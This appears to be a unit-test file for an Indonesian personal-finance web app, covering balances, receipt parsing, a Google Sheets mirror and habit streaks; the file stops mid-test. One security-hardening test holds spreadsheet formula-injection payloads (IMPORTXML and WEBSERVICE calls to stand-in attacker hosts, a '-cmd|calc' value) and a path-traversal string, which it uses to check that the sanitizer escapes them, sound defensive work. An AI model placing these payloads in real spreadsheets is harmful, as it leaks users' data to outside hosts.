import { describe, it } from 'node:test';
import assert from 'node:assert/strict';

import {
  calculateWalletBalances,
  compareTransactionsChronologically,
  computeCategoryFrequencies,
  extractReceiptRef,
  extractTransactionTime,
  fetchAllUserRows,
  isInternalSystemTag,
  mergeEditedTransactionTags,
  normalizeTransactionTime,
  parseUserTagsInput,
  parseUtcTimestampMs,
  resolveTransactionWalletId,
  rupiah,
  rupiahPlain,
  sanitizeSpreadsheetCell,
  setGlobalStealthMode,
  stripSpreadsheetFormulaEscape,
  visibleUserTags,
  withReceiptTag,
} from '../src/lib/financeDataV35.js';
import { buildFinancialForecast, isBillPaidInMonth } from '../src/lib/forecastingV33.js';
import { clearOfflineQueue, enqueueOfflineItem, getOfflineQueue, isNetworkFailure, syncOfflineQueue } from '../src/lib/offlineQueue.js';
import {
  extractReceiptsBucketPath,
  parseIndonesianReceiptText,
  resolveReceiptAttachmentUrl,
  saveReceiptAttachment,
} from '../src/lib/receiptScannerV38.js';
import { buildFinancialWrapped } from '../src/lib/wrappedAnalyticsV38.js';
import {
  buildAppsScriptTemplate,
  buildFullSheetsTables,
  cleanNumeric,
  clearLocalSheetsConfig,
  isValidAppsScriptUrl,
} from '../src/lib/googleSheetsSyncV38.js';
import {
  buildTransactionRowFromPreset,
  calculateLoggingStreak,
  clearLocalHabitCaches,
  clearLocalPresetsCache,
  loadQuickPresets,
  saveQuickPresets,
  shouldShowDailyReminder,
} from '../src/lib/habitsAndPresetsV39.js';
import {
  buildPlanningLiveBadges,
  buildSevenDaySpendingSeries,
  buildTopExpenseCategories,
  COMMAND_ROUTES,
  computeCalendarHeatmapStats,
  computeDampedPull,
  computeDampedSwipe,
  computeScrollRatio,
  computeTargetScrollTop,
  computeWalletAllocations,
  DEFAULT_DASHBOARD_WIDGETS,
  dispatchUiEvent,
  evaluateAmountExpression,
  filterCommandItems,
  getAdjacentMobileTab,
  getSpendingHeatLevel,
  MOBILE_TAB_ROUTES,
  moveDashboardWidget,
  resolveEffectiveDark,
  resolveWalletVisual,
  sanitizeAppearanceSettings,
  sanitizeDashboardLayout,
  shouldCommitSwipe,
  UI_EVENTS,
} from '../src/lib/uiEnhancementsV40.js';
import {
  extractIndonesianAmount,
  isUnboundShortcutPlaceholder,
  matchWalletForBankApp,
  parseBankNotification,
} from '../src/lib/bankNotifParserV41.js';
import {
  buildCashflowSankeyData,
  buildCategoryDonutData,
} from '../src/lib/visualAnalyticsV41.js';
import {
  normalizeMerchantKey,
  resolveLearnedSuggestion,
  shouldAutoApproveMerchant,
} from '../src/lib/merchantMemoryV42.js';
import {
  computeWalletStackLayout,
  HAPTIC_PRESS_TIMING,
  shouldCancelLongPress,
  splitRollingNumberTokens,
  triggerLightHaptic,
} from '../src/lib/iosMotionV42.js';
import {
  buildScrubberSvgGeometry,
  buildWealthTimeline,
  findNearestPointIndex,
} from '../src/lib/wealthScrubberV43.js';
import {
  detectInboxTransferPairs,
  partitionInboxWithPairs,
  pickDefaultAdminFeeCategoryId,
} from '../src/lib/transferPairDetectorV43.js';
import {
  calculateBudgetBurnMetrics,
  calculateGlobalSafeToSpend,
  computeLiquidFillLevel,
  getLiquidJarTheme,
} from '../src/lib/goalsAndBurnRateV43.js';
import {
  clearAllTabCaches,
  getTabCache,
  getTabHeight,
  invalidateTabDataCache,
  setTabCache,
  setTabHeight,
} from '../src/lib/tabViewCacheV43.js';
import {
  buildCoverFlowMonths,
  computeCoverFlowCardTransform,
  computeRadialFanPositions,
  computeSheetDragDismiss,
  computeSpatialBackdropStyle,
  consumePendingCashflowPulse,
  findHoveredRadialAction,
  RADIAL_FAB_ACTIONS,
  triggerCashflowPulse,
} from '../src/lib/iosSpatialV44.js';
import {
  applyKeypadInput,
  buildLiveActivitySummary,
  buildRefundLinkedTags,
  computeAmountDisplayScale,
  findDuplicateTransactionCandidate,
  findRefundMatchCandidate,
  shouldTriggerSwipeBackspace,
} from '../src/lib/iosCraftAndShieldV45.js';

describe('fetchAllUserRows', () => {
  it('fetches all pages beyond the 1,000-row PostgREST limit', async () => {
    const totalRows = Array.from({ length: 2350 }, (_, idx) => ({ id: idx + 1 }));
    const buildQuery = () => ({
      range: async (from, to) => ({
        data: totalRows.slice(from, to + 1),
        error: null,
      }),
    });

    const res = await fetchAllUserRows(buildQuery, 1000);
    assert.equal(res.error, null);
    assert.equal(res.data.length, 2350);
    assert.equal(res.data[0].id, 1);
    assert.equal(res.data[2349].id, 2350);
  });
});

describe('calculateWalletBalances', () => {
  it('includes same-day transactions recorded after reconciliation timestamp while ignoring earlier ones', () => {
    const wallets = [{ id: 'w1', name: 'BCA', saldo_awal: 100000 }];
    const adjustments = [
      {
        wallet_id: 'w1',
        adjustment_date: '2026-11-26',
        actual_balance: 500000,
        created_at: '2026-11-26T08:00:00.000Z',
      },
    ];
    const transactions = [
      {
        wallet_id: 'w1',
        amount: 40000,
        transaction_date: '2026-11-26',
        created_at: '2026-11-26T07:30:00.000Z',
        categories: { type: 'expense' },
      },
      {
        wallet_id: 'w1',
        amount: 35000,
        transaction_date: '2026-11-26',
        created_at: '2026-11-26T12:15:00.000Z',
        categories: { type: 'expense' },
      },
    ];

    const [bca] = calculateWalletBalances(wallets, transactions, [], adjustments, new Date('2026-11-26T15:00:00.000Z'));
    assert.equal(bca.current_balance, 465000);
  });

  it('normalizes offsetless Postgres UTC timestamps consistently with timestamptz reconciliation anchors', () => {
    const expectedMs = Date.parse('2026-12-30T10:44:37.370Z');
    assert.equal(parseUtcTimestampMs('2026-12-30T10:44:37.370626'), expectedMs);
    assert.equal(parseUtcTimestampMs('2026-12-30 10:44:37.370626'), expectedMs);
    assert.equal(parseUtcTimestampMs('2026-12-30T10:44:37.370626+00:00'), expectedMs);
    assert.equal(parseUtcTimestampMs('2026-12-30T10:44:37.370626+00'), expectedMs);
    assert.equal(parseUtcTimestampMs('2026-12-30T17:44:37.370626+07:00'), expectedMs);
    assert.equal(parseUtcTimestampMs('2026-12-30'), Date.parse('2026-12-30T00:00:00.000Z'));

    const wallets = [{ id: 'w-tunai', name: 'Tunai', saldo_awal: 0 }];
    const adjustments = [
      {
        wallet_id: 'w-tunai',
        adjustment_date: '2026-12-30',
        actual_balance: 4000,
        created_at: '2026-12-30T04:49:41.633221+00:00',
      },
    ];
    const transactions = [
      {
        wallet_id: 'w-tunai',
        amount: 25000,
        transaction_date: '2026-12-30',
        created_at: '2026-12-30T03:15:00.123456',
        categories: { type: 'expense' },
      },
      {
        wallet_id: 'w-tunai',
        amount: 10000,
        transaction_date: '2026-12-30',
        created_at: '2026-12-30T10:44:37.370626',
        categories: { type: 'expense' },
      },
    ];
    const transfers = [
      {
        from_wallet_id: 'w-bca',
        to_wallet_id: 'w-tunai',
        amount: 300000,
        transfer_date: '2026-12-30',
        created_at: '2026-12-30T10:45:52.251945+00:00',
      },
    ];

    const [tunai] = calculateWalletBalances(
      wallets,
      transactions,
      transfers,
      adjustments,
      new Date('2026-12-30T12:00:00.000Z'),
    );
    assert.equal(tunai.current_balance, 294000);
  });
});

describe('buildFinancialForecast & isBillPaidInMonth', () => {
  it('recognizes variable-amount bills paid via #bill:<id> tag and protects earmarked funds', () => {
    const sub = { id: 42, name: 'Listrik PLN', amount: 200000, due_date: 20, category_id: 5 };
    const transactions = [
      {
        wallet_id: 'w1',
        amount: 218500,
        category_id: 5,
        transaction_date: '2026-11-10',
        description: 'Listrik PLN',
        tags: ['bill:42', 'tagihan-rutin'],
        categories: { type: 'expense' },
      },
    ];

    assert.equal(isBillPaidInMonth(sub, transactions), true);

    const forecast = buildFinancialForecast({
      transactions,
      wallets: [{ id: 'w1', name: 'BCA', saldo_awal: 1218500 }],
      transfers: [],
      adjustments: [],
      budgets: [],
      subscriptions: [sub],
      recurring: [],
      earmarkedAmount: 300000,
      date: new Date(2026, 10, 15),
    });

    assert.equal(forecast.scheduledExpense, 0);
    assert.equal(forecast.currentLiquidity, 1000000);
    assert.equal(forecast.earmarkedAmount, 300000);
    assert.equal(forecast.safeToSpend, 700000);
  });
});

describe('offlineQueue', () => {
  it('detects network failures and syncs queued rows cleanly', async () => {
    assert.equal(isNetworkFailure(new Error('TypeError: Failed to fetch')), true);
    assert.equal(isNetworkFailure(new Error('violates row-level security policy')), false);

    const store = new Map();
    globalThis.window = {
      localStorage: {
        getItem: (k) => (store.has(k) ? store.get(k) : null),
        setItem: (k, v) => store.set(k, v),
      },
      dispatchEvent: () => {},
    };
    globalThis.CustomEvent = class CustomEvent {
      constructor(name) {
        this.type = name;
      }
    };

    const userId = 'user-123';
    enqueueOfflineItem(userId, {
      targetTable: 'transactions',
      rows: [{ amount: 25000, description: 'Kopi' }],
    });
    assert.equal(getOfflineQueue(userId).length, 1);

    const fakeSupabase = {
      from: () => ({ insert: async () => ({ error: null }) }),
    };

    const result = await syncOfflineQueue(fakeSupabase, userId);
    assert.equal(result.syncedCount, 1);
    assert.equal(result.remainingCount, 0);
  });
});

describe('Stealth Mode & Receipt System Tags', () => {
  it('masks currency in stealth mode while keeping rupiahPlain unmasked and hides internal tags', () => {
    setGlobalStealthMode(true);
    assert.equal(rupiah(150000), 'Rp ••••••');
    assert.match(rupiahPlain(150000), /150\.000/);
    setGlobalStealthMode(false);
    assert.match(rupiah(150000), /150\.000/);

    const tags = withReceiptTag(['bulanan', 'bill:9'], 'https://example.com/r1.webp');
    assert.deepEqual(visibleUserTags(tags), ['bulanan']);
    assert.equal(extractReceiptRef(tags), 'https://example.com/r1.webp');

    // Editing user tags preserves internal bill:* tags while updating/clearing receipt:* tags.
    assert.deepEqual(
      parseUserTagsInput('#kuliah, motor, #kuliah, receipt:fake, bill:fake'),
      ['kuliah', 'motor']
    );
    assert.deepEqual(
      mergeEditedTransactionTags(['lama', 'bill:42', 'receipt:old.webp'], 'baru, #hemat', 'new.webp'),
      ['baru', 'hemat', 'bill:42', 'receipt:new.webp']
    );
    assert.deepEqual(
      mergeEditedTransactionTags(['lama', 'bill:42', 'receipt:old.webp'], 'baru', ''),
      ['baru', 'bill:42']
    );
    assert.deepEqual(
      computeCategoryFrequencies([{ category_id: 2 }, { category_id: 5 }, { category_id: 2 }]),
      { 2: 2, 5: 1 }
    );
  });
});

describe('parseIndonesianReceiptText', () => {
  it('extracts merchant, date, total, wallet, and line items from thermal retail receipts and QRIS proofs', () => {
    const wallets = [
      { id: 'w-bca', name: 'BCA Mobile' },
      { id: 'w-gopay', name: 'GoPay' },
    ];
    const categories = [
      { id: 10, name: 'Makan & Minum', type: 'expense' },
      { id: 20, name: 'Belanja Harian', type: 'expense' },
    ];

    const indomaretReceipt = `
      PT INDOMARCO PRISMATAMA
      24/11/2026 19:42 KASIR: RINA
      INDOMIE GORENG 85G
      2 X 3.200 6.400
      SABUN CAIR 450ML
      1 X 24.900 24.900
      HARGA JUAL : 31.300
      TOTAL BAYAR : 31.300
      TUNAI : 50.000
      KEMBALI : 18.700
    `;

    const parsedRetail = parseIndonesianReceiptText(indomaretReceipt, { wallets, categories });
    assert.equal(parsedRetail.merchant, 'Indomaret');
    assert.equal(parsedRetail.date, '2026-11-24');
    assert.equal(parsedRetail.time, '19:42');
    assert.equal(parsedRetail.amount, 31300);
    assert.equal(parsedRetail.items.length, 2);
    assert.equal(parsedRetail.items[0].amount, 6400);
    assert.equal(parsedRetail.items[1].amount, 24900);

    const qrisProof = `
      Pembayaran QRIS Berhasil
      26 Nov 2026 10:15 WIB
      Merchant: Kopi Kenangan
      Sumber Dana: BCA
      Total Pembayaran
      Rp 48.500
    `;

    const parsedQris = parseIndonesianReceiptText(qrisProof, { wallets, categories });
    assert.equal(parsedQris.type, 'expense');
    assert.equal(parsedQris.merchant, 'Kopi Kenangan');
    assert.equal(parsedQris.date, '2026-11-26');
    assert.equal(parsedQris.time, '10:15');
    assert.equal(parsedQris.amount, 48500);
    assert.equal(parsedQris.matchedWalletId, 'w-bca');
    assert.equal(parsedQris.suggestedCategoryId, '10');
  });

  it('never misclassifies Alfamart/Indomaret into Transport even when English categories put Transport first', () => {
    const englishCategoriesNoShopping = [
      { id: 1, name: 'Transport', icon: 'Car', type: 'expense' },
      { id: 2, name: 'Food and Drink', icon: 'Utensils', type: 'expense' },
      { id: 3, name: 'Coffe', icon: 'Coffee', type: 'expense' },
      { id: 4, name: 'Others', icon: 'LayoutGrid', type: 'expense' },
    ];
    const englishCategoriesWithShopping = [
      ...englishCategoriesNoShopping,
      { id: 5, name: 'Shopping', icon: 'ShoppingCart', type: 'expense' },
    ];

    const realMiniMarketReceipt = `
      RAYA JATITUJUH
      JL. RAYA KADIPATEN-JATIBARANG PANYINGKIRAN
      23.11.26-09:37/4.6.1/FYIJ-9549/DHEAN/01
      FF SKM PUTIH 535 G 1 19700 19,700
      DISKON : (4,800)
      VOUCHER : (400)
      NESCAFE CLSC 10X2G 1 14500 14,500
      KAPAL API SPC 20X6G 1 23900 23,900
      IDM KTG PLSTK 1U SDB 1 300 300
      TOTAL BELANJA : 53,200
      TUNAI : 60,000
      KEMBALI : 6,800
      ANDA HEMAT : 5,200
      PPN : DPP= 44,264 PPN= 5,312
      HARGA JUAL : 48,288
      KONTAK@INDOMARET.CO.ID
      GRATIS ONGKIR 1 JAM SAMPAI
    `;

    // With Shopping category present, retail minimarket maps to Shopping (id 5), never Transport (id 1).
    const withShopping = parseIndonesianReceiptText(realMiniMarketReceipt, {
      wallets: [{ id: 'w-cash', name: 'Tunai' }],
      categories: englishCategoriesWithShopping,
    });
    assert.equal(withShopping.merchant, 'Indomaret');
    assert.equal(withShopping.date, '2026-11-23');
    assert.equal(withShopping.amount, 53200);
    assert.equal(withShopping.matchedWalletId, 'w-cash');
    assert.equal(withShopping.suggestedCategoryId, '5');
    assert.equal(withShopping.items.length, 4);
    assert.equal(withShopping.items.reduce((sum, item) => sum + item.amount, 0), 53200);
    assert.equal(withShopping.items[0].category_id, '2');
    assert.equal(withShopping.items[1].category_id, '3');

    // Without Shopping category, milk + coffee basket maps to Food and Drink (id 2), never Transport (id 1).
    const withoutShopping = parseIndonesianReceiptText(realMiniMarketReceipt, {
      categories: englishCategoriesNoShopping,
    });
    assert.equal(withoutShopping.suggestedCategoryId, '2');

    // Plain Alfamart receipt with non-food household items and no Shopping category falls back to Others (id 4), never Transport (id 1).
    const alfamartHousehold = parseIndonesianReceiptText(
      'PT SUMBER ALFARIA TRIJAYA\nALFAMART\nSABUN MANDI 1 18500 18,500\nTOTAL BELANJA : 18,500',
      { categories: englishCategoriesNoShopping },
    );
    assert.equal(alfamartHousehold.merchant, 'Alfamart');
    assert.equal(alfamartHousehold.suggestedCategoryId, '4');
  });
});

describe('buildFinancialWrapped', () => {
  it('computes real savings rate, busiest day, top merchants, and period savings accurately', () => {
    const transactions = [
      { amount: 10000000, transaction_date: '2026-11-01', description: 'Gaji Bulanan', categories: { name: 'Gaji', type: 'income' } },
      { amount: 120000, transaction_date: '2026-11-07', description: 'Kopi Kenangan', categories: { name: 'Makan & Minum', type: 'expense' } },
      { amount: 65000, transaction_date: '2026-11-14', description: 'Kopi Kenangan', categories: { name: 'Makan & Minum', type: 'expense' } },
      { amount: 450000, transaction_date: '2026-11-14', description: 'Super Indo', categories: { name: 'Belanja', type: 'expense' } },
      { amount: 800000, transaction_date: '2026-10-12', description: 'Super Indo', categories: { name: 'Belanja', type: 'expense' } },
    ];

    const wrapped = buildFinancialWrapped({
      transactions,
      anchorDate: new Date(2026, 10, 20),
      cycleMode: 'calendar',
    });

    assert.equal(wrapped.hasData, true);
    assert.equal(wrapped.income, 10000000);
    assert.equal(wrapped.expense, 635000);
    assert.equal(Math.round(wrapped.savingsRate), 94);
    assert.equal(wrapped.busiestWeekday.name, 'Sabtu');
    assert.equal(wrapped.topMerchants[0].name, 'Kopi Kenangan');
    assert.equal(wrapped.topMerchants[0].count, 2);
    assert.equal(wrapped.biggestSaving.name, 'Belanja');
    assert.equal(wrapped.biggestSaving.savedAmount, 350000);
  });
});

describe('Google Sheets Full-History Mirror (googleSheetsSyncV38)', () => {
  it('validates Google Apps Script URLs and embeds secret token into Code.gs template', () => {
    assert.equal(isValidAppsScriptUrl('https://script.google.com/macros/s/AKfycb123/exec'), true);
    assert.equal(isValidAppsScriptUrl('http://script.google.com/macros/s/AKfycb123/exec'), false);
    assert.equal(isValidAppsScriptUrl('https://evil.example.com/macros/s/AKfycb123/exec'), false);

    const code = buildAppsScriptTemplate('my_secret_token_99');
    assert.match(code, /const SECRET_TOKEN = "my_secret_token_99";/);
    assert.match(code, /action === "sync_snapshot"/);
    assert.match(code, /action === "pull_snapshot"/);
    assert.match(code, /renderExecutiveDashboard/);
    assert.doesNotMatch(code, /setFontSize\(\d+\.\d+\)/);

    assert.equal(cleanNumeric('Rp 1.250.000'), 1250000);
    assert.equal(cleanNumeric('-Rp 45.000'), -45000);
    assert.equal(cleanNumeric('(Rp 45.000)'), -45000);
    assert.equal(cleanNumeric('Rp 0'), 0);
    assert.equal(cleanNumeric('-'), 0);
  });

  it('builds all 7 mirror sheets containing 100% of historical transactions from day 1', () => {
    const wallets = [
      { id: 'w-bca', name: 'BCA', saldo_awal: 1000000, created_at: '2025-01-01T00:00:00Z' },
      { id: 'w-cash', name: 'Tunai', saldo_awal: 200000, created_at: '2025-01-01T00:00:00Z' },
    ];
    const transactions = [
      {
        id: 101,
        amount: 5000000,
        transaction_date: '2025-01-25',
        description: 'Gaji Pertama',
        category_id: 1,
        wallet_id: 'w-bca',
        payment_method: 'BCA',
        tags: ['gaji', 'receipt:idb:r1'],
        created_at: '2025-01-25T09:00:00Z',
        categories: { name: 'Salary', type: 'income' },
        wallets: { name: 'BCA' },
      },
      {
        id: 202,
        amount: 53200,
        transaction_date: '2026-11-23',
        description: 'Indomaret',
        category_id: 2,
        wallet_id: 'w-cash',
        payment_method: 'Tunai',
        tags: ['harian'],
        created_at: '2026-11-23T10:00:00Z',
        categories: { name: 'Shopping', type: 'expense' },
        wallets: { name: 'Tunai' },
      },
    ];
    const transfers = [
      {
        id: 301,
        from_wallet_id: 'w-bca',
        to_wallet_id: 'w-cash',
        amount: 300000,
        transfer_date: '2026-11-01',
        note: 'Tarik ATM',
        created_at: '2026-11-01T08:00:00Z',
      },
    ];
    const debts = [
      {
        id: 401,
        kind: 'receivable',
        counterparty: 'Budi',
        original_amount: 150000,
        due_date: '2026-12-01',
        note: 'Talangan makan',
      },
    ];
    const debtPayments = [{ debt_id: 401, amount: 50000 }];

    const snapshot = buildFullSheetsTables({
      userEmail: 'lar@example.com',
      transactions,
      wallets,
      transfers,
      adjustments: [],
      debts,
      debtPayments,
      syncedAt: new Date('2026-11-27T10:00:00Z'),
    });

    assert.equal(snapshot.txCount, 2);
    assert.equal(snapshot.walletCount, 2);
    assert.deepEqual(Object.keys(snapshot.tables), [
      'Ringkasan',
      'Transaksi',
      'Per_Bulan',
      'Dompet',
      'Transfer',
      'Rekonsiliasi',
      'Utang_Piutang',
    ]);

    // Both old (2025-01-25) and recent (2026-11-23) transactions are mirrored, and internal receipt tags are stripped.
    assert.equal(snapshot.tables.Transaksi.rows.length, 2);
    assert.equal(snapshot.tables.Transaksi.rows[0][1], '2025-01-25');
    assert.equal(snapshot.tables.Transaksi.rows[0][11], 'gaji');
    assert.equal(snapshot.tables.Transaksi.rows[1][1], '2026-11-23');
    assert.equal(snapshot.tables.Per_Bulan.rows.length, 2);
    assert.equal(snapshot.tables.Utang_Piutang.rows[0][5], 100000);
    assert.equal(snapshot.tables.Ringkasan.meta.txCount, 2);
    assert.equal(snapshot.tables.Ringkasan.meta.totalIncome, 5000000);
    assert.equal(snapshot.tables.Ringkasan.meta.totalExpense, 53200);
  });
});

describe('Security Hardening V3.9 (formula guard, private receipts, logout cleanup)', () => {
  it('neutralizes spreadsheet formula injection and restores clean text on round-trip import', () => {
    const payload = '=IMPORTXML("https://attacker.example/leak", "//a")';
    const escaped = sanitizeSpreadsheetCell(payload);
    assert.equal(escaped, `'${payload}`);
    assert.equal(stripSpreadsheetFormulaEscape(escaped), payload);
    assert.equal(stripSpreadsheetFormulaEscape(payload), payload);

    assert.equal(sanitizeSpreadsheetCell('+628123456789'), "'+628123456789");
    assert.equal(sanitizeSpreadsheetCell('  -cmd|calc'), "'  -cmd|calc");
    assert.equal(sanitizeSpreadsheetCell('@SUM(A1:A5)'), "'@SUM(A1:A5)");
    assert.equal(sanitizeSpreadsheetCell('\t=1+1'), "'\t=1+1");
    assert.equal(sanitizeSpreadsheetCell('Indomaret'), 'Indomaret');
    assert.equal(sanitizeSpreadsheetCell('-'), '-');
    assert.equal(sanitizeSpreadsheetCell(53200), 53200);

    const mirror = buildFullSheetsTables({
      userEmail: '=evil@example.com',
      transactions: [
        {
          id: 9,
          amount: 20000,
          transaction_date: '2026-11-29',
          description: '=WEBSERVICE("https://evil.tld")',
          category_id: 1,
          wallet_id: 'w1',
          payment_method: '+BCA',
          tags: ['@tag'],
          categories: { name: '-Food', type: 'expense' },
          wallets: { name: '+Dompet' },
        },
      ],
      wallets: [{ id: 'w1', name: '+Dompet', saldo_awal: 0 }],
    });

    assert.equal(mirror.tables.Transaksi.rows[0][5], "'-Food");
    assert.equal(mirror.tables.Transaksi.rows[0][7], "'+Dompet");
    assert.equal(mirror.tables.Transaksi.rows[0][8], '\'=WEBSERVICE("https://evil.tld")');
    assert.equal(mirror.tables.Transaksi.rows[0][10], "'+BCA");
    assert.equal(mirror.tables.Transaksi.rows[0][11], "'@tag");
    assert.equal(mirror.tables.Ringkasan.meta.userEmail, "'=evil@example.com");
  });

  it('stores private receipt references and resolves signed URLs for both new and legacy receipt paths', async () => {
    assert.equal(
      extractReceiptsBucketPath('storage:receipts/user-1/1700000-abc.webp'),
      'user-1/1700000-abc.webp'
    );
    assert.equal(
      extractReceiptsBucketPath('https://xyz.supabase.co/storage/v1/object/public/receipts/user-1/old%20receipt.webp?t=1'),
      'user-1/old receipt.webp'
    );
    assert.equal(extractReceiptsBucketPath('storage:receipts/../other/secret.webp'), '');

    const mockSupabase = {
      storage: {
        from: (bucket) => ({
          upload: async () => ({ error: bucket === 'receipts' ? null : new Error('unexpected bucket') }),
          createSignedUrl: async (objectPath, ttl) => ({
            data: { signedUrl: `https://xyz.supabase.co/storage/v1/object/sign/receipts/${encodeURIComponent(objectPath)}?exp=${ttl}` },
            error: null,
          }),
          getPublicUrl: (objectPath) => ({
            data: { publicUrl: `https://xyz.supabase.co/storage/v1/object/public/receipts/${objectPath}` },
          }),
        }),
      },
    };

    const savedRef = await saveReceiptAttachment(mockSupabase, 'user-1', { type: 'image/webp' });
    assert.match(savedRef, /^storage:receipts\/user-1\//);

    const signedNew = await resolveReceiptAttachmentUrl(savedRef, mockSupabase);
    assert.match(signedNew, /\/object\/sign\/receipts\/user-1%2F.*exp=3600/);

    const legacyUrl = 'https://xyz.supabase.co/storage/v1/object/public/receipts/user-1/legacy.webp';
    const signedLegacy = await resolveReceiptAttachmentUrl(legacyUrl, mockSupabase);
    assert.equal(
      signedLegacy,
      'https://xyz.supabase.co/storage/v1/object/sign/receipts/user-1%2Flegacy.webp?exp=3600'
    );
  });

  it('wipes local Google Sheets secret cache and offline queue on logout cleanup', () => {
    const store = new Map([
      ['lar-finance-gsheets-config:u-77', JSON.stringify({ secretToken: 'secret-123' })],
      ['lar-finance-offline-queue:u-77', JSON.stringify([{ queueId: 'q1', rows: [] }])],
    ]);
    globalThis.window = {
      localStorage: {
        getItem: (k) => (store.has(k) ? store.get(k) : null),
        setItem: (k, v) => store.set(k, v),
        removeItem: (k) => store.delete(k),
      },
      dispatchEvent: () => {},
    };

    clearLocalSheetsConfig('u-77');
    clearOfflineQueue('u-77');

    assert.equal(store.has('lar-finance-gsheets-config:u-77'), false);
    assert.equal(store.has('lar-finance-offline-queue:u-77'), false);
  });
});

describe('Optional Transaction Time (HH:mm)', () => {
  it('normalizes optional wall-clock time, hides internal time:* tags, preserves time across tag edits, and sorts same-day transactions chronologically', () => {
    assert.equal(normalizeTransactionTime(''), '');
    assert.equal(normalizeTransactionTime(null), '');
    assert.equal(normalizeTransactionTime('9:05'), '09:05');
    assert.equal(normalizeTransactionTime('14.37'), '14:37');
    assert.equal(normalizeTransactionTime('23:59:12'), '23:59');
    assert.equal(normalizeTransactionTime('25:00'), '');

    const createdTags = withReceiptTag(['sarapan', 'bill:7'], 'storage:receipts/u1/r.webp', '08:15');
    assert.deepEqual(visibleUserTags(createdTags), ['sarapan']);
    assert.equal(extractTransactionTime(createdTags), '08:15');
    assert.equal(extractReceiptRef(createdTags), 'storage:receipts/u1/r.webp');

    // Editing user tags alone preserves existing time:08:15 when nextTransactionTime is omitted.
    const preserved = mergeEditedTransactionTags(createdTags, 'sarapan, kantor', 'storage:receipts/u1/r.webp');
    assert.equal(extractTransactionTime(preserved), '08:15');
    assert.deepEqual(visibleUserTags(preserved), ['sarapan', 'kantor']);

    // Updating or clearing time in Edit Transaction modal updates or removes time:* cleanly.
    const updatedTime = mergeEditedTransactionTags(createdTags, 'sarapan', 'storage:receipts/u1/r.webp', '19:40');
    assert.equal(extractTransactionTime(updatedTime), '19:40');

    const clearedTime = mergeEditedTransactionTags(updatedTime, 'sarapan', 'storage:receipts/u1/r.webp', '');
    assert.equal(extractTransactionTime(clearedTime), '');

    const morningLoggedLate = {
      id: 10,
      transaction_date: '2026-12-04',
      created_at: '2026-12-04T21:00:00Z',
      tags: ['time:07:30'],
    };
    const eveningLoggedEarlier = {
      id: 9,
      transaction_date: '2026-12-04',
      created_at: '2026-12-04T19:05:00Z',
      tags: ['time:19:00'],
    };
    const sorted = [morningLoggedLate, eveningLoggedEarlier].sort(compareTransactionsChronologically);
    assert.equal(sorted[0].id, 9);
    assert.equal(sorted[1].id, 10);

    // Google Sheets mirror keeps Nominal at column index 9 (10th column) and appends Jam at column index 14 (15th column).
    const mirror = buildFullSheetsTables({
      userEmail: 'gilar@example.com',
      transactions: [
        {
          id: 55,
          amount: 18000,
          transaction_date: '2026-12-04',
          description: 'Kopi Pagi',
          tags: ['ngopi', 'time:08:20'],
          categories: { name: 'Coffee', type: 'expense' },
          wallets: { name: 'Tunai' },
        },
      ],
      wallets: [{ id: 'w1', name: 'Tunai', saldo_awal: 100000 }],
    });
    assert.equal(mirror.tables.Transaksi.headers[9], 'Nominal');
    assert.equal(mirror.tables.Transaksi.headers[14], 'Jam');
    assert.equal(mirror.tables.Transaksi.rows[0][9], 18000);
    assert.equal(mirror.tables.Transaksi.rows[0][11], 'ngopi');
    assert.equal(mirror.tables.Transaksi.rows[0][14], '08:20');
  });
});

describe('Quick Presets & Daily Logging Streak/Reminder (habitsAndPresetsV39)', () => {
  it('computes real logging streaks, yesterday grace window, broken streaks, bestStreak, and 7-day check-in strip', () => {
    const now = new Date(2026, 11, 10, 21, 0, 0); // 2026-12-10 21:00

    const activeToday = calculateLoggingStreak(
      [
        { transaction_date: '2026-12-01' },
        { transaction_date: '2026-12-02' },
        { transaction_date: '2026-12-03' },
        { transaction_date: '2026-12-04' },
        // gap on Dec 5
        { transaction_date: '2026-12-08' },
        { transaction_date: '2026-12-09' },
        { transaction_date: '2026-12-10' },
        { transaction_date: '2026-12-10' },
        // future scheduled date ignored for streak
        { transaction_date: '2026-12-15' },
      ],
      now
    );

    assert.equal(activeToday.currentStreak, 3);
    assert.equal(activeToday.bestStreak, 4);
    assert.equal(activeToday.todayCount, 2);
    assert.equal(activeToday.loggedToday, true);
    assert.equal(activeToday.atRisk, false);
    assert.equal(activeToday.last7Days.length, 7);
    assert.equal(activeToday.last7Days[6].date, '2026-12-10');
    assert.equal(activeToday.last7Days[6].logged, true);
    assert.equal(activeToday.last7Days[6].count, 2);
    assert.equal(activeToday.last7Days[6].isToday, true);

    // Not yet logged today, logged yesterday -> streak stays alive as atRisk
    const graceWindow = calculateLoggingStreak(
      [
        { transaction_date: '2026-12-08' },
        { transaction_date: '2026-12-09' },
      ],
      now
    );
    assert.equal(graceWindow.currentStreak, 2);
    assert.equal(graceWindow.loggedToday, false);
    assert.equal(graceWindow.atRisk, true);

    // Broken streak (last log two days ago)
    const broken = calculateLoggingStreak([{ transaction_date: '2026-12-08' }], now);
    assert.equal(broken.currentStreak, 0);
    assert.equal(broken.bestStreak, 1);
    assert.equal(broken.atRisk, false);
  });

  it('triggers evening check-in reminder only after reminderTime when unlogged and undismissed', () => {
    const settings = { enabled: true, reminderTime: '20:30', browserNotify: false };
    const beforeTime = new Date(2026, 11, 10, 19, 45, 0);
    const atTime = new Date(2026, 11, 10, 20, 30, 0);

    assert.equal(shouldShowDailyReminder({ settings, loggedToday: false, dismissedDate: '', now: beforeTime }), false);
    assert.equal(shouldShowDailyReminder({ settings, loggedToday: false, dismissedDate: '', now: atTime }), true);
    assert.equal(shouldShowDailyReminder({ settings, loggedToday: true, dismissedDate: '', now: atTime }), false);
    assert.equal(shouldShowDailyReminder({ settings, loggedToday: false, dismissedDate: '2026-12-10', now: atTime }), false);
    assert.equal(
      shouldShowDailyReminder({ settings: { ...settings, enabled: false }, loggedToday: false, dismissedDate: '', now: atTime }),
      false
    );
  });

  it('builds 1-click transaction rows from presets with optional current time and cleans caches on logout', async () => {
    const wallets = [{ id: 'w-tunai', name: 'Tunai' }];
    const categories = [{ id: 12, name: 'Transport', type: 'expense' }];
    const now = new Date(2026, 11, 10, 7, 15, 0);

    const withTime = buildTransactionRowFromPreset({
      preset: {
        id: 'p1',
        label: 'Bensin Motor',
        type: 'expense',
        amount: 30000,
        wallet_id: 'w-tunai',
        category_id: '12',
        description: 'Pertalite',
        tags: ['motor', 'harian'],
        includeCurrentTime: true,
      },
      userId: 'u-1',
      wallets,
      categories,
      now,
    });
    assert.equal(withTime.error, null);
    assert.equal(withTime.row.amount, 30000);
    assert.equal(withTime.row.transaction_date, '2026-12-10');
